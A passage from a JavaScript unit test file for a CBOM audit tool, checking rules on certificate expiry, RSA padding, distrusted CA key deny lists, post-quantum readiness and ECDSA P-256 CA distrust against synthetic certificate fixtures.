            notValidAfter: "2020-01-01T00:00:00Z",
          },
        },
      },
    ]);
    const findings5 = await evaluateRule(rule5, bomExpiredCert);
    assert.ok(findings5.length > 0, "Should detect expired certificate");
    assert.strictEqual(findings5[0].ruleId, "CBC-001");
    const bomLegacyPropOnly = makeBom([
      {
        type: "cryptographic-asset",
        name: "legacy-marker",
        properties: [{ name: "cdx:cert:isExpired", value: "true" }],
        cryptoProperties: {
          assetType: "certificate",
          certificateProperties: {
            subjectName: "CN=legacy.example.com",
          },
        },
      },
    ]);
    assert.strictEqual(
      (await evaluateRule(rule5, bomLegacyPropOnly)).length,
      0,
      "the old isExpired property alone no longer fires the rule",
    );

    // CBS-005 and CBS-006: RSA encryption without OAEP, read from the
    // padding the JS source analysis records. The encrypting rsaEncryption
    // component fires, raw at high severity and PKCS #1 v1.5 at medium, and
    // the OAEP component and the signing rsaEncryption stay silent. A
    // component whose usages both encrypt and sign has no primitive, so its
    // PKCS #1 v1.5 padding may belong to the signature and CBS-006 does not
    // fire on it.
    const rule6 = rules.find((r) => r.id === "CBS-005");
    const rule7 = rules.find((r) => r.id === "CBS-006");
    assert.ok(rule6, "CBS-005 rule should exist");
    assert.ok(rule7, "CBS-006 rule should exist");
    const rsaPaddingBom = makeBom([
      {
        type: "cryptographic-asset",
        name: "rsaEncryption",
        "bom-ref": "crypto/algorithm/rsaEncryption@1.2.840.113549.1.1.1",
        cryptoProperties: {
          assetType: "algorithm",
          oid: "1.2.840.113549.1.1.1",
          algorithmProperties: {
            algorithmFamily: "RSA",
            primitive: "pke",
            cryptoFunctions: ["encrypt"],
          },
        },
        properties: [{ name: "cdx:crypto:padding", value: "raw" }],
      },
      {
        type: "cryptographic-asset",
        name: "rsaEncryption",
        "bom-ref": "crypto/algorithm/rsaEncryption@1.2.840.113549.1.1.1-2048",
        cryptoProperties: {
          assetType: "algorithm",
          oid: "1.2.840.113549.1.1.1",
          algorithmProperties: {
            algorithmFamily: "RSA",
            primitive: "pke",
            cryptoFunctions: ["encrypt", "sign"],
          },
        },
        properties: [{ name: "cdx:crypto:padding", value: "pkcs1v15" }],
      },
      {
        type: "cryptographic-asset",
        name: "id-RSAES-OAEP",
        "bom-ref": "crypto/algorithm/id-RSAES-OAEP@1.2.840.113549.1.1.7",
        cryptoProperties: {
          assetType: "algorithm",
          oid: "1.2.840.113549.1.1.7",
          algorithmProperties: {
            algorithmFamily: "RSA",
            primitive: "pke",
            cryptoFunctions: ["encrypt"],
            padding: "oaep",
          },
        },
        properties: [{ name: "cdx:crypto:padding", value: "oaep" }],
      },
      {
        type: "cryptographic-asset",
        name: "rsaEncryption",
        "bom-ref": "crypto/algorithm/rsaEncryption@mixed",
        cryptoProperties: {
          assetType: "algorithm",
          oid: "1.2.840.113549.1.1.1",
          algorithmProperties: {
            algorithmFamily: "RSA",
            cryptoFunctions: ["encrypt", "sign"],
          },
        },
        properties: [
          { name: "cdx:crypto:padding", value: "pkcs1v15" },
          { name: "cdx:crypto:padding", value: "oaep" },
        ],
      },
      {
        type: "cryptographic-asset",
        name: "rsaEncryption",
        "bom-ref": "crypto/algorithm/rsaEncryption@signature-only",
        cryptoProperties: {
          assetType: "algorithm",
          oid: "1.2.840.113549.1.1.1",
          algorithmProperties: {
            algorithmFamily: "RSA",
            cryptoFunctions: ["sign"],
          },
        },
        properties: [{ name: "cdx:crypto:padding", value: "pkcs1v15" }],
      },
    ]);
    const rawFindings = await evaluateRule(rule6, rsaPaddingBom);
    assert.strictEqual(
      rawFindings.length,
      1,
      "only the raw RSA component fires",
    );
    assert.strictEqual(rawFindings[0].severity, "high");
    const pkcs1Findings = await evaluateRule(rule7, rsaPaddingBom);
    assert.strictEqual(
      pkcs1Findings.length,
      1,
      "the PKCS #1 v1.5 encryption fires, the signing-only component does not",
    );
    assert.strictEqual(pkcs1Findings[0].severity, "medium");
  });

  await it("supports $now() and $toMillis() in rule conditions", async () => {
    // CBC-001/CBC-002 are time-relative: this pins the engine's JSONata to a
    // version whose $now() and $toMillis() actually evaluate.
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBC-002");
    assert.ok(rule);
    const bom = makeBom([
      {
        type: "cryptographic-asset",
        name: "soon-cert",
        cryptoProperties: {
          assetType: "certificate",
          certificateProperties: {
            notValidAfter: new Date(Date.now() + 5 * 86400000)
              .toISOString()
              .replace(/\.\d{3}Z$/, "Z"),
          },
        },
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "$now()/$toMillis() arithmetic works");
  });

  await it("CBC-002 flags certificates expiring within 30 days only", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBC-002");
    const certAt = (days) => ({
      type: "cryptographic-asset",
      name: `cert-${days}`,
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: {
          notValidAfter: new Date(Date.now() + days * 86400000)
            .toISOString()
            .replace(/\.\d{3}Z$/, "Z"),
        },
      },
    });
    const findings = await evaluateRule(
      rule,
      makeBom([certAt(5), certAt(400)]),
    );
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0]._match.name, "cert-5");
  });

  await it("parseCertificateEndMillis() reads date-only values as the end of the UTC day", () => {
    assert.strictEqual(
      parseCertificateEndMillis("2026-01-31"),
      Date.UTC(2026, 0, 31, 23, 59, 59, 999),
    );
    assert.strictEqual(
      parseCertificateEndMillis("2026-01-31T10:00:00Z"),
      Date.UTC(2026, 0, 31, 10),
    );
    assert.strictEqual(
      parseCertificateEndMillis("2028-02-29"),
      Date.UTC(2028, 1, 29, 23, 59, 59, 999),
    );
    for (const bad of [
      "garbage",
      "",
      "2026-02-30",
      "2026-13-01",
      "2026-1-1",
      "2026-01-31 10:00:00",
      "2026-01-31T25:00:00Z",
      undefined,
      null,
      20260131,
    ]) {
      assert.strictEqual(parseCertificateEndMillis(bad), undefined, `${bad}`);
    }
  });

  await it("CBC-001/CBC-002 handle date-only notValidAfter", async () => {
    const rules = await builtInRules();
    const expired = rules.find((r) => r.id === "CBC-001");
    const soon = rules.find((r) => r.id === "CBC-002");
    const day = (offsetDays) =>
      new Date(Date.now() + offsetDays * 86400000).toISOString().slice(0, 10);
    const cert = (name, notValidAfter) => ({
      type: "cryptographic-asset",
      name,
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: { notValidAfter },
      },
    });
    const bom = makeBom([
      cert("date-expired", day(-3)),
      cert("date-today", day(0)),
      cert("date-soon", day(5)),
      cert("date-far", day(400)),
      cert("garbage", "not-a-date"),
      cert("impossible", "2026-02-30"),
    ]);
    const names = async (rule) =>
      (await evaluateRule(rule, bom)).map((f) => f._match.name).sort();
    assert.deepStrictEqual(await names(expired), ["date-expired"]);
    // The boundary day itself is still valid, so it expires within 30 days.
    assert.deepStrictEqual(await names(soon), ["date-soon", "date-today"]);
  });

  await it("CBC-005 handles date-only notValidAfter", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBC-005");
    const cert = (name, notValidAfter) => ({
      type: "cryptographic-asset",
      name,
      properties: [
        { name: "cdx:crypto:certRole", value: "root" },
        {
          name: "cdx:crypto:publicKeyAlgorithmOid",
          value: "1.2.840.113549.1.1.1",
        },
        {
          name: "cdx:crypto:signatureAlgorithmOid",
          value: "1.2.840.113549.1.1.11",
        },
      ],
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: { notValidAfter },
      },
    });
    const bom = makeBom([
      cert("date-past-cutoff", "2040-06-30"),
      cert("date-before-cutoff", "2030-01-01"),
      cert("timestamp-past-cutoff", "2040-06-30T00:00:00Z"),
      cert("garbage", "soon"),
      cert("last-day-before", "2032-12-31"),
      cert("cutoff-day", "2033-01-01"),
    ]);
    const names = (await evaluateRule(rule, bom))
      .map((f) => f._match.name)
      .sort();
    assert.deepStrictEqual(names, [
      "cutoff-day",
      "date-past-cutoff",
      "timestamp-past-cutoff",
    ]);
  });

  await it("CBC-003/CBC-004 fire for Go-distrusted keys and their issuances", async () => {
    const rules = await builtInRules();
    const rule3 = rules.find((r) => r.id === "CBC-003");
    const rule4 = rules.find((r) => r.id === "CBC-004");
    const denySpki =
      "ebed6475c2c2d80fcb199f3fe8dd6e6b3ce60b77eb15d4e42c3dec0c6f5b5105";
    const bom = makeBom([
      {
        type: "cryptographic-asset",
        name: "distrusted-int",
        "bom-ref": "crypto/certificate/distrusted-int@sha256:x",
        cryptoProperties: { assetType: "certificate" },
        properties: [
          { name: "cdx:crypto:spkiSha256", value: denySpki },
          { name: "cdx:crypto:subjectKeyId", value: "cafe" },
        ],
      },
      {
        type: "cryptographic-asset",
        name: "distrusted-key",
        "bom-ref": `crypto/public-key/x@spki-sha256:${denySpki}`,
        cryptoProperties: { assetType: "related-crypto-material" },
        properties: [{ name: "cdx:crypto:spkiSha256", value: denySpki }],
      },
      {
        type: "cryptographic-asset",
        name: "victim-leaf",
        "bom-ref": "crypto/certificate/victim-leaf@sha256:y",
        cryptoProperties: { assetType: "certificate" },
        properties: [
          { name: "cdx:crypto:spkiSha256", value: "aa" },
          { name: "cdx:crypto:authorityKeyId", value: "cafe" },
        ],
      },
      {
        type: "cryptographic-asset",
        name: "other-leaf",
        cryptoProperties: { assetType: "certificate" },
        properties: [{ name: "cdx:crypto:spkiSha256", value: "bb" }],
      },
    ]);
    const findings3 = await evaluateRule(rule3, bom);
    assert.strictEqual(findings3.length, 2, "certificate and key both match");
    const findings4 = await evaluateRule(rule4, bom);
    assert.strictEqual(
      findings4.length,
      1,
      "the leaf issued under the key matches",
    );
    assert.strictEqual(findings4[0]._match.name, "victim-leaf");
    // The issuerSpkiSha256 path matches too, not just the AKI path.
    const bomIssuerProp = makeBom([
      {
        type: "cryptographic-asset",
        name: "victim-leaf-2",
        cryptoProperties: { assetType: "certificate" },
        properties: [
          { name: "cdx:crypto:spkiSha256", value: "cc" },
          { name: "cdx:crypto:issuerSpkiSha256", value: denySpki },
          { name: "cdx:crypto:issuerSpkiSha256", value: "dd" },
        ],
      },
    ]);
    assert.strictEqual(
      (await evaluateRule(rule4, bomIssuerProp)).length,
      1,
      "repeatable issuerSpkiSha256 matches any value",
    );
  });

  await it("CBC-003/CBC-004 match a custom deny list through --bom-audit-rules-dir", async () => {
    const { mkdtempSync, writeFileSync, rmSync } = await import("node:fs");
    const { tmpdir } = await import("node:os");
    const { join } = await import("node:path");
    const work = mkdtempSync(join(tmpdir(), "cdxgen-rules-dir-"));
    try {
      // A copy of the shipped rule with one extra SPKI: the documented way
      // users bring their own deny list.
      const fixtureSpki =
        "1111111111111111111111111111111111111111111111111111111111111111";
      const source = readFileSync(
        join(RULES_DIR, "cbom-security.yaml"),
        "utf-8",
      );
      const needle =
        '"92c063d67e8f14db71d288e11266ffdaf69cbf115f7bab14f3bc2f68d25e0e30"';
      assert.strictEqual(
        source.split(needle).length,
        3,
        "two deny lists to extend",
      );
      const custom = source
        .split(needle)
        .join(`${needle},\n        "${fixtureSpki}"`)
        .replace("id: CBC-003", "id: CBC-003-CUSTOM")
        .replace("id: CBC-004", "id: CBC-004-CUSTOM");
      writeFileSync(join(work, "custom-denylist.yaml"), custom);
      const rules = await loadRules(work);
      const custom3 = rules.find((r) => r.id === "CBC-003-CUSTOM");
      assert.ok(custom3, "custom rule loads from the rules dir");
      const bom = makeBom([
        {
          type: "cryptographic-asset",
          name: "internal-ca",
          cryptoProperties: { assetType: "certificate" },
          properties: [{ name: "cdx:crypto:spkiSha256", value: fixtureSpki }],
        },
      ]);
      assert.strictEqual((await evaluateRule(custom3, bom)).length, 1);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  await it("CBC-003/CBC-004 fire on observed chains through a custom deny list", async () => {
    const { mkdtempSync, writeFileSync, rmSync } = await import("node:fs");
    const { tmpdir } = await import("node:os");
    // The real observed-chain fixtures (safer-exec 1.2.0 against the
    // generated servers): the presented intermediate's SPKI becomes a custom
    // deny-list entry, and the BOM merges the observed model with the
    // on-disk producer that verified the issuer edge.
    const chainDir = join(
      __dirname,
      "..",
      "..",
      "..",
      "test",
      "data",
      "tracebom-chain",
    );
    const cryptoResult = JSON.parse(
      readFileSync(join(chainDir, "crypto-result.json"), "utf-8"),
    );
    const chainEntries = cryptoResult.ciphers.flatMap(
      (cipher) => cipher.chain || [],
    );
    const intermediate = chainEntries.find(
      (entry) => entry.name === "Tracebom Test Intermediate",
    );
    const leafEntry = chainEntries.find(
      (entry) =>
        entry.name === "localhost" &&
        entry.issuer === "CN=Tracebom Test Intermediate",
    );
    assert.ok(intermediate, "fixture intermediate");
    assert.ok(leafEntry, "fixture leaf");
    const observed = observedChainComponents(
      cryptoResult,
      new Set(["crypto/protocol/TLSv1.2@1.2"]),
    );

    const work = mkdtempSync(join(tmpdir(), "cdxgen-rules-dir-"));
    try {
      const source = readFileSync(
        join(RULES_DIR, "cbom-security.yaml"),
        "utf-8",
      );
      const needle =
        '"92c063d67e8f14db71d288e11266ffdaf69cbf115f7bab14f3bc2f68d25e0e30"';
      assert.strictEqual(
        source.split(needle).length,
        3,
        "two deny lists to extend",
      );
      const custom = source
        .split(needle)
        .join(`${needle},\n        "${intermediate.spkiSha256}"`)
        .replace("id: CBC-003", "id: CBC-003-CUSTOM")
        .replace("id: CBC-004", "id: CBC-004-CUSTOM");
      writeFileSync(join(work, "custom-denylist.yaml"), custom);
      const rules = await loadRules(work);
      const custom3 = rules.find((rule) => rule.id === "CBC-003-CUSTOM");
      const custom4 = rules.find((rule) => rule.id === "CBC-004-CUSTOM");
      assert.ok(custom3, "custom CBC-003 loads");
      assert.ok(custom4, "custom CBC-004 loads");

      // Observed chains alone: the denylisted intermediate and its key match
      // CBC-003, but nothing matches CBC-004 — a presented order is never
      // treated as proof of issuance. This must run before the merge below:
      // mergeDuplicateCryptoComponents rewrites the first list's components
      // in place.
      const observedOnly = await Promise.all([
        evaluateRule(custom3, makeBom(observed.components)),
        evaluateRule(custom4, makeBom(observed.components)),
      ]);
      assert.strictEqual(observedOnly[0].length, 2);
      assert.strictEqual(
        observedOnly[1].length,
        0,
        "no issuance claim comes from the chain alone",
      );

      // The on-disk producer: the committed fixture certificates as a CA
      // bundle, with verified issuer edges (the real fallback path). Merged
      // with the observed model, the leaf's verified issuer edge points at
      // the denylisted key, and the flagged leaf carries the server that
      // presented it — Q3 answered.
      const collector = new CertificateCollector();
      for (const pem of ["c-leaf.pem", "c-int.pem", "c-root.pem"]) {
        collector.addRecord(
          certRecordFromDer(
            pemCertificateDerBlocks(
              readFileSync(join(chainDir, pem), "utf-8"),
            )[0],
            {
              location: "/etc/ssl/certs/ca-certificates.crt",
              sourceType: "ca-store",
            },
          ),
        );
      }
      const diskRecords = [...collector.recordsBySha.values()];
      linkFallbackIssuers(diskRecords);
      const disk = new CertificateCollector();
      disk.addRecords(diskRecords);
      const merged = mergeDuplicateCryptoComponents([
        ...observed.components,
        ...disk.build().components,
      ]);
      const findings3 = await evaluateRule(custom3, makeBom(merged));
      const findings4 = await evaluateRule(custom4, makeBom(merged));
      assert.strictEqual(findings3.length, 2);
      assert.strictEqual(findings4.length, 1);
      const matched = findings4[0]._match;
      assert.strictEqual(
        matched.properties.find(
          (property) => property.name === "cdx:crypto:spkiSha256",
        )?.value,
        leafEntry.spkiSha256,
      );
      assert.ok(
        matched.evidence.occurrences.some((occurrence) =>
          occurrence.location.startsWith("tls://"),
        ),
        "the flagged leaf was observed on a server",
      );
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  await it("CBC-005/CBC-006/CBC-007 classify post-quantum readiness", async () => {
    const rules = await builtInRules();
    const cert = (name, props, notValidAfter) => ({
      type: "cryptographic-asset",
      name,
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: {
          notValidAfter: notValidAfter || "2037-01-01T00:00:00Z",
        },
      },
      properties: props.map(([k, v]) => ({ name: k, value: v })),
    });
    // CBC-005: classical-only CA valid past the cutoff.
    const findings5 = await evaluateRule(
      rules.find((r) => r.id === "CBC-005"),
      makeBom([
        cert("old-root", [
          ["cdx:crypto:certRole", "root"],
          ["cdx:crypto:publicKeyAlgorithmOid", "1.2.840.113549.1.1.1"],
          ["cdx:crypto:signatureAlgorithmOid", "1.2.840.113549.1.1.11"],
        ]),
        cert(
          "fresh-root",
          [
            ["cdx:crypto:certRole", "root"],
            ["cdx:crypto:publicKeyAlgorithmOid", "1.2.840.113549.1.1.1"],
            ["cdx:crypto:signatureAlgorithmOid", "1.2.840.113549.1.1.11"],
          ],
          "2030-01-01T00:00:00Z",
        ),
        cert("pq-root", [
          ["cdx:crypto:certRole", "root"],
          ["cdx:crypto:publicKeyAlgorithmOid", "2.16.840.1.101.3.4.3.18"],
          ["cdx:crypto:signatureAlgorithmOid", "2.16.840.1.101.3.4.3.18"],
        ]),
        cert("leaf", [
          ["cdx:crypto:certRole", "leaf"],
          ["cdx:crypto:publicKeyAlgorithmOid", "1.2.840.113549.1.1.1"],
          ["cdx:crypto:signatureAlgorithmOid", "1.2.840.113549.1.1.11"],
        ]),
      ]),
    );
    assert.strictEqual(
      findings5.length,
      1,
      "only the classical CA past the cutoff",
    );
    assert.strictEqual(findings5[0]._match.name, "old-root");
    // CBC-006: post-quantum key certified classically.
    const findings6 = await evaluateRule(
      rules.find((r) => r.id === "CBC-006"),
      makeBom([
        cert("hybrid-victim", [
          ["cdx:crypto:publicKeyAlgorithmOid", "2.16.840.1.101.3.4.4.2"],
          ["cdx:crypto:signatureAlgorithmOid", "1.2.840.113549.1.1.11"],
          ["cdx:crypto:signatureAlgorithm", "SHA256-RSA"],
        ]),
        cert("fully-pq", [
          ["cdx:crypto:publicKeyAlgorithmOid", "2.16.840.1.101.3.4.4.2"],
          ["cdx:crypto:signatureAlgorithmOid", "2.16.840.1.101.3.4.3.18"],
        ]),
        cert("fully-classical", [
          ["cdx:crypto:publicKeyAlgorithmOid", "1.2.840.113549.1.1.1"],
          ["cdx:crypto:signatureAlgorithmOid", "1.2.840.113549.1.1.11"],
        ]),
      ]),
    );
    assert.strictEqual(findings6.length, 1);
    assert.strictEqual(findings6[0]._match.name, "hybrid-victim");
    // A composite signature (RFC 10073) is not a classical one: a pure
    // post-quantum key under a composite CA is not CBC-006 (issue 4983).
    const findings6b = await evaluateRule(
      rules.find((r) => r.id === "CBC-006"),
      makeBom([
        cert("pq-under-composite", [
          ["cdx:crypto:publicKeyAlgorithmOid", "2.16.840.1.101.3.4.4.2"],
          ["cdx:crypto:signatureAlgorithmOid", "1.3.6.1.5.5.7.6.46"],
        ]),
      ]),
    );
    assert.strictEqual(findings6b.length, 0);
    // CBC-007: dotted-OID algorithm names.
    const findings7 = await evaluateRule(
      rules.find((r) => r.id === "CBC-007"),
      makeBom([
        cert("composite-cert", [
          ["cdx:crypto:signatureAlgorithm", "2.16.840.1.114027.80.6.2"],
        ]),
        cert("normal-cert", [["cdx:crypto:signatureAlgorithm", "SHA256-RSA"]]),
        {
          type: "cryptographic-asset",
          name: "2.16.840.1.114027.80.6.1",
          cryptoProperties: { assetType: "related-crypto-material" },
        },
      ]),
    );
    assert.strictEqual(
      findings7.length,
      2,
      "certificate and key both report their OID",
    );
    // A public-key component is not a certificate; the message names the
    // component without calling it one.
    assert.ok(
      !rules.find((r) => r.id === "CBC-007").message.startsWith("Certificate"),
      "CBC-007 does not call a public-key component a certificate",
    );
  });

  await it("CBC-006 leaves a certificate with an unknown signature OID to CBC-007 (issue 5088)", async () => {
    const rules = await builtInRules();
    const fixtureBom = JSON.parse(
      readFileSync(
        join(
          __dirname,
          "..",
          "..",
          "..",
          "test",
          "data",
          "cbom-mtc-unsigned.cdx.json",
        ),
        "utf-8",
      ),
    );
    // The rules read the derived cdx:crypto: properties, exactly as the audit
    // does before it evaluates them.
    applyDerivedCertificateProperties(fixtureBom);
    const findings6 = await evaluateRule(
      rules.find((r) => r.id === "CBC-006"),
      fixtureBom,
    );
    // The ML-DSA key under the classical RSA signature is the one certificate
    // the rule still reports; the certificate whose signature OID no table
    // knows is not thereby classical, and it carries a name now, so its
    // message never prints null.
    assert.deepStrictEqual(
      findings6.map((f) => f._match.name),
      ["hybrid-control.example"],
    );
    assert.ok(
      findings6[0].message.includes("SHA256-RSA"),
      findings6[0].message,
    );
    assert.ok(!findings6[0].message.includes("null"), findings6[0].message);
    const findings7 = await evaluateRule(
      rules.find((r) => r.id === "CBC-007"),
      fixtureBom,
    );
    // The Merkle tree proof and the unsigned certificate carry registry
    // names, so only the truly unknown OID is reported as unrecognised.
    assert.deepStrictEqual(
      findings7.map((f) => f._match.name),
      ["site.example (simulated)"],
    );
    assert.ok(
      findings7[0].message.includes("1.3.6.1.4.1.99999.1"),
      findings7[0].message,
    );
  });

  await it("CBC-006 and CBC-007 stay silent on the CBOM reported in issue 5088", async () => {
    const rules = await builtInRules();
    const reportedBom = JSON.parse(
      readFileSync(
        join(
          __dirname,
          "..",
          "..",
          "..",
          "test",
          "data",
          "cbom-mtc-reported.cdx.json",
        ),
        "utf-8",
      ),
    );
    applyDerivedCertificateProperties(reportedBom);
    for (const id of ["CBC-006", "CBC-007"]) {
      const findings = await evaluateRule(
        rules.find((r) => r.id === id),
        reportedBom,
      );
      assert.deepStrictEqual(
        findings.map((f) => f.message),
        [],
        `${id} reports nothing for the Merkle tree certificates`,
      );
    }
  });

  await it("CBC-007 names the signature OID when the certificate carries no name for it", async () => {
    const rules = await builtInRules();
    const findings = await evaluateRule(
      rules.find((r) => r.id === "CBC-007"),
      makeBom([
        {
          type: "cryptographic-asset",
          name: "oid-only.example",
          properties: [
            {
              name: "cdx:crypto:signatureAlgorithmOid",
              value: "1.3.6.1.4.1.99999.7",
            },
          ],
          cryptoProperties: { assetType: "certificate" },
        },
      ]),
    );
    assert.strictEqual(findings.length, 1);
    assert.ok(
      findings[0].message.includes("'1.3.6.1.4.1.99999.7'"),
      findings[0].message,
    );
  });

  await it("CBC-005 leaves composite CAs out and reads past 2032 as 2033 onward (issue 4983)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBC-005");
    const cert = (name, keyOid, sigOid, notValidAfter) => ({
      type: "cryptographic-asset",
      name,
      properties: [
        { name: "cdx:crypto:certRole", value: "root" },
        { name: "cdx:crypto:publicKeyAlgorithmOid", value: keyOid },
        { name: "cdx:crypto:signatureAlgorithmOid", value: sigOid },
      ],
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: { notValidAfter },
      },
    });
    const composite = "1.3.6.1.5.5.7.6.46";
    const findings = await evaluateRule(
      rule,
      makeBom([
        // A composite CA: neither classical, whatever its validity.
        cert("composite-root", composite, composite, "2037-01-01T00:00:00Z"),
        // NIST plans to disallow quantum-vulnerable algorithms after 2032: a
        // classical CA expiring within 2032 is not past the cutoff, and one
        // still valid at the first instant of 2033 is.
        cert(
          "last-second-2032-root",
          "1.2.840.113549.1.1.1",
          "1.2.840.113549.1.1.11",
          "2032-12-31T23:59:59Z",
        ),
        cert(
          "new-year-root",
          "1.2.840.113549.1.1.1",
          "1.2.840.113549.1.1.11",
          "2033-01-01T00:00:00Z",
        ),
        // The cutoff is the same for a key on a curve NIST disallows earlier.
        cert(
          "ed25519-2032-root",
          "1.3.101.112",
          "1.3.101.112",
          "2032-12-31T23:59:59Z",
        ),
        cert(
          "ed25519-2033-root",
          "1.3.101.112",
          "1.3.101.112",
          "2033-01-01T00:00:00Z",
        ),
      ]),
    );
    assert.strictEqual(
      findings.length,
      2,
      "the classical CAs valid at or past the 2033 cutoff, not the composite one",
    );
    assert.deepStrictEqual(findings.map((f) => f._match.name).sort(), [
      "ed25519-2033-root",
      "new-year-root",
    ]);
  });

  await it("CBC-011/CBC-012/CBC-013 fire for ECDSA P-256 CA keys and their issuances (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const rule13 = rules.find((r) => r.id === "CBC-013");
    assert.ok(rule11, "CBC-011 rule should exist");
    assert.ok(rule12, "CBC-012 rule should exist");
    assert.ok(rule13, "CBC-013 rule should exist");
    assert.strictEqual(rule11.severity, "high");
    assert.strictEqual(rule12.severity, "low");
    assert.strictEqual(rule13.severity, "high");

    // The components of the issue's three chains, in the shapes a scan
    // writes: the P-256 keys as public-key components, the certificates
    // linked to them through relatedCryptographicAssets. Chain A is P-256 at
    // every level, chain B is a P-256 intermediate under a P-384 root with an
    // RSA leaf, and chain C is the control, whose P-256 leaf key is fine
    // because Chrome distrusts CA keys, not leaf keys.
    const spki = {
      rootA: "a1".repeat(32),
      intA: "b2".repeat(32),
      intB: "c3".repeat(32),
      intC: "d4".repeat(32),
    };
    const keyComponent = (keyName, hash) => ({
      type: "cryptographic-asset",
      name: keyName,
      "bom-ref": `crypto/public-key/${keyName}@spki-sha256:${hash}`,
      cryptoProperties: { assetType: "related-crypto-material" },
      properties: [{ name: "cdx:crypto:spkiSha256", value: hash }],
    });
    const certComponent = (name, props, related) => ({
      type: "cryptographic-asset",
      name,
      "bom-ref": `crypto/certificate/${name}@sha256:${name}`,
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: {
          ...(related ? { relatedCryptographicAssets: related } : {}),
        },
      },
      properties: props.map(([k, v]) => ({ name: k, value: v })),
    });
    const p256Key = (hash) => [
      {
        type: "publicKey",
        ref: `crypto/public-key/ECDSA-P256@spki-sha256:${hash}`,
      },
    ];
    const bom = makeBom([
      keyComponent("ECDSA-P256", spki.rootA),
      keyComponent("ECDSA-P256", spki.intA),
      keyComponent("ECDSA-P256", spki.intB),
      keyComponent("ECDSA-P384", spki.intC),
      certComponent(
        "Repro P-256 Root A",
        [
          ["cdx:crypto:certRole", "root"],
          ["cdx:crypto:subjectKeyId", "ski-roota"],
        ],
        p256Key(spki.rootA),
      ),
      certComponent(
        "Repro P-256 Intermediate A",
        [
          ["cdx:crypto:certRole", "intermediate"],
          ["cdx:crypto:subjectKeyId", "ski-inta"],
        ],
        p256Key(spki.intA),
      ),
      certComponent(
        "Repro P-256 Intermediate B",
        [
          ["cdx:crypto:certRole", "intermediate"],
          ["cdx:crypto:subjectKeyId", "ski-intb"],
        ],
        p256Key(spki.intB),
      ),
      certComponent(
        "Repro P-384 Root B",
        [["cdx:crypto:certRole", "root"]],
        [
          {
            type: "publicKey",
            ref: `crypto/public-key/ECDSA-P384@spki-sha256:${"e5".repeat(32)}`,
          },
        ],
      ),
      certComponent(
        "Repro P-384 Intermediate C",
        [
          ["cdx:crypto:certRole", "intermediate"],
          ["cdx:crypto:subjectKeyId", "ski-intc"],
        ],
        [
          {
            type: "publicKey",
            ref: `crypto/public-key/ECDSA-P384@spki-sha256:${spki.intC}`,
          },
        ],
      ),
      // Chain A's leaf has a P-256 key of its own on top of the P-256
      // issuer, and chain B's leaf is RSA: both are what the leaf rule
      // reports. Chain C's leaf has a P-256 key but a P-384 issuer, so it
      // must stay out.
      certComponent(
        "shop.example.test",
        [
          ["cdx:crypto:certRole", "leaf"],
          ["cdx:crypto:issuerSpkiSha256", spki.intA],
        ],
        p256Key("f6".repeat(32)),
      ),
      certComponent(
        "api.example.test",
        [
          ["cdx:crypto:certRole", "leaf"],
          ["cdx:crypto:authorityKeyId", "ski-intb"],
        ],
        [
          {
            type: "publicKey",
            ref: `crypto/public-key/RSA-2048@spki-sha256:${"07".repeat(32)}`,
          },
        ],
      ),
      certComponent(
        "ok.example.test",
        [
          ["cdx:crypto:certRole", "leaf"],
          ["cdx:crypto:issuerSpkiSha256", spki.intC],
          ["cdx:crypto:authorityKeyId", "ski-intc"],
        ],
        p256Key("18".repeat(32)),
      ),
    ]);

    const findings11 = await evaluateRule(rule11, bom);
    assert.strictEqual(
      findings11.length,
      3,
      "the three P-256 CAs of chains A and B, not the P-384 ones",
    );
    assert.deepEqual(findings11.map((f) => f._match.name).sort(), [
      "Repro P-256 Intermediate A",
      "Repro P-256 Intermediate B",
      "Repro P-256 Root A",
    ]);
    assert.ok(
      findings11[0].message.includes("15 March 2027"),
      "the date in the message",
    );
    assert.ok(
      rule11.mitigation.includes("keeping-https-connections-safe-in-chrome") &&
        rule13.mitigation.includes("keeping-https-connections-safe-in-chrome"),
      "the Chrome announcement in the mitigations",
    );
    assert.strictEqual(
      (await evaluateRule(rule12, bom)).length,
      0,
      "nothing claims a trust store yet",
    );
    const findings13 = await evaluateRule(rule13, bom);
    assert.deepEqual(
      findings13.map((f) => f._match.name).sort(),
      ["api.example.test", "shop.example.test"],
      "the leaves under a P-256 CA, through issuerSpkiSha256 and authorityKeyId",
    );

    // safer-exec writes the same facts with subjectPublicKeyRef instead of
    // relatedCryptographicAssets; the rules read both shapes.
    const viaSubjectRef = makeBom(
      bom.components.map((component) => {
        const certProps = component.cryptoProperties?.certificateProperties;
        if (!certProps) {
          return component;
        }
        const publicKeyRef = certProps.relatedCryptographicAssets?.find(
          (asset) => asset.type === "publicKey",
        )?.ref;
        const { relatedCryptographicAssets, ...rest } = certProps;
        return {
          ...component,
          cryptoProperties: {
            ...component.cryptoProperties,
            certificateProperties: {
              ...rest,
              ...(publicKeyRef ? { subjectPublicKeyRef: publicKeyRef } : {}),
            },
          },
        };
      }),
    );
    assert.strictEqual(
      (await evaluateRule(rule11, viaSubjectRef)).length,
      3,
      "the CA rule reads subjectPublicKeyRef",
    );
    assert.strictEqual(
      (await evaluateRule(rule13, viaSubjectRef)).length,
      2,
      "the leaf rule reads subjectPublicKeyRef",
    );

    // A P-256 root in a host trust store is not itself a mistake, so it
    // moves to the low-severity rule. The plugin derives trustDomain from
    // the path and names a real store ca-store, apt, rpm or apk; a plain
    // directory scan writes generic, which is not a trust store.
    const rootInStore = (value) =>
      makeBom(
        bom.components.map((component) =>
          component.name === "Repro P-256 Root A"
            ? {
                ...component,
                properties: [
                  ...component.properties,
